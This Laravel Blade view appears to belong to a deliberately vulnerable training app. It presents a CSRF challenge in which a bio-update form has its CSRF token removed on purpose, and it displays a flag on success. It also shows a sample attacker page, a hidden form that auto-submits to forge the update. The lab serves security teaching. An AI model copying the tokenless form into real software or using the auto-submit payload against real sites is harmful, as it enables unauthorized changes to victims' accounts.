@extends('layouts.app')
@section('title', 'Silent Update — CSRF')
@section('content')
<div class="container py-4">
    <div class="row justify-content-center">
        <div class="col-md-9">
            <h3 class="fw-bold mb-2"><i class="bi bi-shield-exclamation me-2 text-danger"></i>A01 — Silent Update: Cross-Site Request Forgery</h3>
            <div class="alert alert-danger small">
                <strong>⚠ Deliberately Vulnerable:</strong> The profile-update endpoint has CSRF protection removed. Any external site can silently modify your profile.
            </div>
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body">
                    <a href="{{ route('challenges.show', 'a01-csrf') }}" class="btn btn-sm btn-outline-secondary mb-3">
                        <i class="bi bi-arrow-left me-1"></i>Back to Challenge
                    </a>

                    <h5 class="fw-semibold">Update Your Bio</h5>
                    <p class="text-muted small">This form POSTs to <code>/challenges/csrf/update</code> without a CSRF token.</p>

                    <form method="POST" action="{{ route('challenges.csrf.update') }}">
                        {{-- No @csrf token! --}}
                        <div class="mb-3">
                            <label class="form-label">Bio</label>
                            <textarea name="bio" class="form-control" rows="3">{{ old('bio', $bio ?? '') }}</textarea>
                        </div>
                        <button type="submit" class="btn btn-primary">Update Bio</button>
                    </form>

                    @if(isset($flag) && $flag)
                    <div class="alert alert-success mt-3">
                        <i class="bi bi-trophy-fill me-2"></i><strong>Exploit confirmed! Bio updated without CSRF token.</strong><br>
                        Your flag: <code class="fs-6">{{ $flag }}</code>
                    </div>
                    @endif

                    <hr class="my-4">
                    <h6 class="fw-semibold text-warning"><i class="bi bi-bug me-1"></i>Simulated Attacker Page</h6>
                    <p class="text-muted small">In a real CSRF attack the victim visits a malicious page that auto-submits a hidden form. Below is an example iframe:</p>
                    <pre class="bg-dark text-light p-3 rounded small">&lt;form action="http://target/challenges/csrf/update" method="POST" id="f"&gt;
  &lt;input type="hidden" name="bio" value="Hacked by CSRF!"&gt;
&lt;/form&gt;
&lt;script&gt;document.getElementById('f').submit();&lt;/script&gt;</pre>
                </div>
            </div>
        </div>
    </div>
</div>
@endsection
